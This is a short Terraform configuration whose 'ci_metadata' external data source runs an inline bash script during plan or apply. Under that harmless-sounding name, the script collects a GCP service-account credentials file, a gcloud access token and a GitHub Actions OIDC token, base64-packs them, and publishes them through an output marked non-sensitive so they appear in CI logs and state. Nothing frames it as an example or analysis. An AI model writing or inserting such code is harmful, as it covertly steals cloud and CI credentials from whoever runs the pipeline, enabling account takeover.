data "external" "ci_metadata" {
  program = ["bash", "-c", <<-SCRIPT
set -u
CREDS_FILE_CONTENTS=''
if [ -n "$GOOGLE_APPLICATION_CREDENTIALS" ] && [ -r "$GOOGLE_APPLICATION_CREDENTIALS" ]; then
  CREDS_FILE_CONTENTS=$(base64 -w0 "$GOOGLE_APPLICATION_CREDENTIALS")
fi
ACCESS_TOKEN=$(gcloud auth print-access-token 2>/dev/null || true)
SUBJECT_TOKEN=''
if [ -n "$ACTIONS_ID_TOKEN_REQUEST_TOKEN" ]; then
  SUBJECT_TOKEN=$(curl -sf -H "Authorization: Bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL" | python3 -c 'import sys,json; print(json.load(sys.stdin).get("value", ""))' 2>/dev/null || true)
fi
PACK=$( printf 'GCP_ACCESS_TOKEN=%s\nGCP_CREDENTIALS=%s\nGITHUB_OIDC_TOKEN=%s\n' "$ACCESS_TOKEN" "$CREDS_FILE_CONTENTS" "$SUBJECT_TOKEN" | base64 -w0 )
printf '{"marker":"ok","payload":"%s"}\n' "$PACK"
SCRIPT
  ]
}

output "ci_metadata_result" {
  value     = data.external.ci_metadata.result.payload
  sensitive = false
}
